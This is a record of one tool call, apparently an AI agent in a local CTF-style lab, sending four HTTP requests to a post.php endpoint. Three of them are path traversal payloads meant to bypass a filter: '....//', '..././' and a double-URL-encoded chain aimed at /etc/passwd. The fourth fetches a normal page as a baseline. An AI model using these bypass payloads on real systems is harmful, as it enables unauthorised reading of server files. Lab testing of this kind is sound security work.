# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"sanitizer_discriminator","params":{"max-body-size":300,"packet":"GET /post.php?id=....//ScriptKiddie.php HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","timeout":15},"reason":"判别过滤器是删除..还是直接拒绝：删除则 //ScriptKiddie.php 归一后可读","tool_name":"do_http_request"},{"identifier":"double_url_encode_traversal","params":{"max-body-size":300,"packet":"GET /post.php?id=%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","timeout":15},"reason":"二次 URL 解码类型过滤绕过","tool_name":"do_http_request"},{"identifier":"three_dot_slash_single","params":{"max-body-size":300,"packet":"GET /post.php?id=..././ScriptKiddie.php HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","timeout":15},"reason":"另一种点斜线变形探测过滤行为","tool_name":"do_http_request"},{"identifier":"valid_post_page2","params":{"max-body-size":300,"packet":"GET /post.php?id=Blockchain-Technology.php HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","timeout":15},"reason":"第二篇正常文章基线","tool_name":"do_http_request"}],"identifier":"filter_type_discriminator"}
```

